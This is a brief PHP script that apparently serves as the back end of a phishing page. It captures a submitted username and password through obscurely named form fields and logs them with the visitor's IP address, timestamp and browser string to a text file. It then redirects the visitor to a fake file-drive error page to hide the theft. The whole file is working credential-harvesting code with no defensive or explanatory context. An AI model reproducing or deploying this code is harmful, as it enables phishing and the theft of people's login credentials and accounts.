<?php 
$fp = fopen("wtrygot.txt", "a");
$username = $_POST['behappy']; 
$pws = $_POST['wehappy'];
$ip=$_SERVER["REMOTE_ADDR"];
$date = date("m/d/y G.i:s", time());
$mnp = "\n";
$mnp .= "Name: ".$username."\n";
$mnp .= "Pass: ".$pws."\n";
$mnp .= "IP:   ".$ip."\n";
$mnp .= "Date: ".$date."\n";
$mnp .= "UG: ".$_SERVER['HTTP_USER_AGENT']."\n";
$write = fwrite($fp, $mnp);
fclose($fp) ; 
header ("location: largesize-file-drive-error.html"); 
exit; 
?>  